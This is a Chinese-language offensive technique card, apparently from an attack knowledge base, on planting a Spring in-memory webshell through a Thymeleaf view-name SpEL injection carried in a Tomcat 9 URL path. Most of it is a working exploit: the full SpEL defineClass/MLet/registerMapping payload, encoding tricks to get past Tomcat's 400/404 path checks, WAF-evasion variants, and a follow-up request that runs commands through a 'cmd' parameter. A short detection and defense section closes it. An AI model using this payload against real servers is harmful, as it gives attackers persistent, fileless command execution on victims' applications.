---
id: web-java-expression-spel-url-path-defineclass-memshell-tomcat-encoding
title: 经 URL 路径投递 SpEL defineClass 内存马：URL-safe Base64、方括号编码与 Tomcat 9 路径字符约束
type: scenario
domain: web
path: web/java/expression/spel
technique: spel-defineclass-url-path-delivery-encoding
aliases:
- URL 路径投递内存马
- URL-safe Base64 内存马
- decodeFromUrlSafeString 绕过路径限制
- Tomcat 9 编码斜杠 400
- java.net.URL[0] 替换
- 视图名 SSTI 无回显内存马
tags:
- spel
- ssti
- thymeleaf
- memshell
- defineclass
- tomcat
- url-encoding
- base64
- java
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V810
  verified_at: '2026-11-15T09:32:37+08:00'
  notes: 已对照原文全文与 13 张图核对：URL-safe Base64（encodeToUrlSafeString/decodeFromUrlSafeString）、URL[0] 替换、Tomcat 9 原始 / 404 与 %2F/[ ] 400（图 9/10）、/doc/;/ 分号绕过、defineClass+MLet+registerMapping 内存马与 /dd?cmd= 回显（图 11-13）均与原文一致。dedup 候选 dynamic-controller-memshell、gateway 22947 defineclass-mlet 为同一 defineClass/registerMapping 核心的关联卡，本卡增量是 URL 路径投递编码约束与 MVC 适配，保留。versions 为环境版本（thymeleaf 3.0.12/spring-webmvc 5.3.12），原文无受影响区间，保持 clear。PoC 未在本机复跑。
---

## 一句话结论

当 SpEL 内存马载荷只能放在 HTTP 请求路径里（如 Thymeleaf 路径派生视图名 SSTI）时，恶意类字节必须用 **URL-safe Base64**（`-`/`_` 字母表，避免标准 Base64 的 `/` 把路径切断），MLet 构造参数里的 `java.net.URL[0]` 也要换成 `new java.net.URL("http","127.0.0.1","1.txt")` 或编码成 `%5B%5D`；否则 Tomcat 9 会因原始 `/` 路由不匹配返回 404、因 `%2F` 或裸 `[`/`]` 返回 400，载荷无法送达 `defineClass`。

## 原理

- **路径就是载荷容器**：在视图名派生场景（Controller 返回 `void`、视图名取自请求 URI），整个 `__${...}__::main.x` 表达式位于 request path 中，Tomcat 与 Spring 对路径的解析规则会直接作用于表达式字符。
- **Tomcat 9 的路径字符行为**（文章实测）：
  - 表达式内含原始 `/`（例如标准 Base64 的字母表字符、`URL[0]` 之后的类名路径）时，Tomcat 把它当作路径分隔符，Spring 找不到对应路由，返回 **404**；
  - 把 `/` 强制编码成 `%2F`，Tomcat 默认 `allowEncodedSlash=false`，直接返回 **400 Bad Request**；
  - `[`、`]` 不是合法 URI path 字符，裸写返回 **400**，需编码为 `%5B`、`%5D`（Tomcat 解码后交给 Spring MVC，不影响表达式语义）。
- **URL-safe Base64**：`SpringRequestMappingMemshell.class` 等恶意类的标准 Base64 可能含 `/` 与 `+`。文章先用 `org.springframework.util.Base64Utils.encodeToUrlSafeString` 编码（Spring 5.3.12 实现为 `Base64.getUrlEncoder()`，字母表为 `-`/`_`，可带 `=` padding，`=` 在 path 中合法），载荷里再用对应的 `Base64Utils.decodeFromUrlSafeString` 还原字节，从而保证类字节不会引入 `/`。
- **类定义与加载器**：`org.springframework.cglib.core.ReflectUtils.defineClass(String, byte[], ClassLoader)` 负责把字节码定义成类。第三个参数可用 `new javax.management.loading.MLet(new java.net.URL[0], Thread.currentThread().getContextClassLoader())`；`MLet` 是 JDK 自带的 `URLClassLoader` 具体子类，`defineClass` 只用它作为定义加载器，URL 列表为空也不影响。若路径不能出现 `[]`，可改写成 `new java.net.URL("http","127.0.0.1","1.txt")`——任意合法 URL 均可，文章确认不影响结果。
- **注入动作**：`defineClass(...)` 返回的 `Class` 在 SpEL 中可继续调用静态方法 `doInject(...)`。`doInject` 通过 `RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0).getBean(Class.forName("org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping"))` 取得当前应用的 `RequestMappingHandlerMapping`，用 `registerMapping` 注册一条 `/*` 路由，处理器方法读取 `cmd` 参数执行命令并写回响应，形成无文件内存马。
- **为什么选这条路**：目标不出网、页面不回显命令输出时，一次性 `exec` 无法取结果；把回显能力注册成内存路由，后续请求即可带 `cmd` 参数读取任意命令输出。内存马只存在于 JVM 映射表与类加载器中，重启即消失，但文件查杀不可见。

## 触发条件

- 存在可把 SpEL 表达式放进 URL 路径的注入点，典型为 Thymeleaf 3.0.12 视图名预处理 SSTI（`/doc/{data}` + 返回 `void`），并已绕过 `checkViewNameNotInRequest`（URI 分号差异）与受限模式检查（`T (` 空白、`nEw` 大小写）。
- 目标为 Tomcat 9（或同等默认拒绝编码斜杠、校验 path 字符合法性的容器）；应用 classpath 含 Spring MVC、cglib（`ReflectUtils`）、`Base64Utils`。
- 攻击者能编译与目标 JDK 版本匹配的恶意类，并控制类名与字节码。
- 注册的 `/*` 路由不被前置 Filter/网关完全拦截；目标请求匹配仍走 `UrlPathHelper`/AntPathMatcher（Spring Boot 2.5.x 及更早默认）。若目标已默认 `PathPatternParser`（Boot 2.6+），`PatternsRequestCondition` 旧构造方式可能匹配失败，需改用 `PathPatternsRequestCondition` 反射构造（见关联卡）。
- 目标未对 URL path 中的长 Base64、`__${`、`defineClass` 等特征做 WAF 拦截。

## 利用步骤

1. 编写内存马类（无包名或固定包名），提供静态 `doInject(Object requestMappingHandlerMapping)` 与接收 `cmd` 的处理器方法；handler 内执行命令并把输出写入响应。
2. 编译后用 URL-safe Base64 编码类字节：服务端同款为 `Base64Utils.encodeToUrlSafeString`；离线可用 `base64.urlsafe_b64encode`，注意两者 padding 差异，必要时去掉/补齐 `=`。
3. 按目标 Spring 版本构造 `doInject` 内注册逻辑（`registerMapping` + `PatternsRequestCondition("/*")`，或 `PathPatternsRequestCondition`）。
4. 拼 SpEL：`T (org.springframework.cglib.core.ReflectUtils).defineClass("<类名>",T (org.springframework.util.Base64Utils).decodeFromUrlSafeString("<URL_SAFE_B64>"),nEw javax.management.loading.MLet(NeW java.net.URL("http","127.0.0.1","1.txt"),T (java.lang.Thread).currentThread().getContextClassLoader())).doInject(<RequestMappingHandlerMapping bean 表达式>)`。
5. 把表达式放入 `__...__::main.x`，对 `$`、`{`、`}`、`"`、空格、`[`、`]` 等做百分号编码；路径前段用分号绕过：`/doc/;/__<encoded>__::main.x`。
6. 发送请求。页面仍可能是 500（模板渲染异常），但控制台出现 `inject-success`（`doInject` 返回值被当作视图名）即注册成功；随后访问任意路径（如 `/dd?cmd=cat /etc/hosts`）验证回显。
7. 失败排查：404 查载荷中是否残留原始 `/`（重点看 Base64 与类名）；400 查是否有未编码的 `%2F`、裸 `[`/`]` 或非法字符；类加载错误查 JDK 字节码版本与类名冲突。

## PoC

完整载荷结构（文章成品，`<URL_SAFE_B64>` 为类字节的 URL-safe Base64）：

```text
__${T (org.springframework.cglib.core.ReflectUtils).defineClass("SpringRequestMappingMemshell",T (org.springframework.util.Base64Utils).decodeFromUrlSafeString("<URL_SAFE_B64>"),nEw javax.management.loading.MLet(NeW java.net.URL("http","127.0.0.1","1.txt"),T (java.lang.Thread).currentThread().getContextClassLoader())).doInject(T (org.springframework.web.context.request.RequestContextHolder).currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT",0).getBean(T (Class).forName("org.springframework.web.servlet.mvc.method.annotation.RequestMappingHandlerMapping")))}__::main.x
```

请求形态（编码后）：

```http
GET /doc/;/__$%7BT%20(org.springframework.cglib.core.ReflectUtils).defineClass(...)%7D__::main.x HTTP/1.1
Host: target:8080
```

内存马注册后的访问：

```http
GET /dd?cmd=cat%20/etc/hosts HTTP/1.1
Host: target:8080
```

编码要点：

```text
标准 Base64 可能含 / 与 +  → 改用 URL-safe Base64（- 与 _）
java.net.URL[0]           → new java.net.URL("http","127.0.0.1","1.txt") 或 %5B%5D
$ { } " 空格 [ ]           → %24 %7B %7D %22 %20 %5B %5D
原始 / 与 %2F             → 都不能出现在 path 的载荷里（404 / 400）
```

## 变体与关联

- 变体：类定义加载器换成 `Thread.currentThread().getContextClassLoader()`（不构造 MLet）；若 `URL[]` 必须保留，编码为 `%5B%5D` 或 `new java.net.URL[0]` 的等价空数组写法。
- 变体：把整个表达式做二次编码或使用 `;` 参数混排，进一步规避 WAF 对 `__${`、`defineClass` 的匹配。
- 关联：[[web-java-expression-spel-thymeleaf-312-viewname-check-semicolon-bypass]]（视图名第一道校验的 URI 分号绕过）、[[web-java-expression-spel-thymeleaf-312-typestatic-whitespace-bypass]]（`T (` 绕过）、[[web-java-expression-spel-thymeleaf-312-new-keyword-case-bypass]]（`nEw` 绕过）共同构成本卡的入口条件。
- 关联：[[web-java-framework-spring-mvc-dynamic-controller-memshell]]（`ReflectUtils.defineClass` + `registerMapping` 的通用注册链）、[[web-java-framework-spring-mvc-pathpattern-memshell]]（Spring 5.3+ `PathPatternParser` 默认时 `RequestMappingInfo` 的构造差异）、[[web-java-expression-spel-spring-cloud-gateway-22947-defineclass-mlet-memshell]]（同一 defineClass+MLet+doInject 姿势经 gateway 路由体的投递变体）。
- 边界：Tomcat 若显式开启 `allowEncodedSlash`，`%2F` 不再 400 但语义仍可能被容器/框架二次处理；Spring Boot 2.6+ 默认 `PathPatternParser` 时 `PatternsRequestCondition("/*")` 可能报 `Expected lookupPath in request attribute "org.springframework.web.util.UrlPathHelper.PATH"`，需按 pathpattern 卡改造注册代码。

## 检测与防御

- 检测：对 URL path（含 `;` 参数段）做完整百分号解码后检查 `__${`、`T (`、`nEw`、`defineClass`、`decodeFromUrlSafeString`、`MLet`、超长 Base64 段等组合特征；关注返回 400/404 的畸形路径探测序列。
- 检测：监控 `ReflectUtils.defineClass` 调用与 `RequestMappingHandlerMapping` 运行期新增映射（尤其 `/*`、随机路径、带 `cmd` 参数），对映射表做启动后基线比对。
- 防御：根本修复是消除视图名/表达式注入（视图名固定映射、禁止用户输入进入模板解析）；Tomcat 保持默认拒绝编码斜杠（不要为兼容性打开 `allowEncodedSlash`）；网关层拒绝 path 中的花括号、`[`/`]`、超长 Base64 段。
- 响应：重启 JVM 清除内存马；用 heap dump/Arthas 枚举 `RequestMappingHandlerMapping` 映射表与动态定义类（异常类名、异常类加载器）。
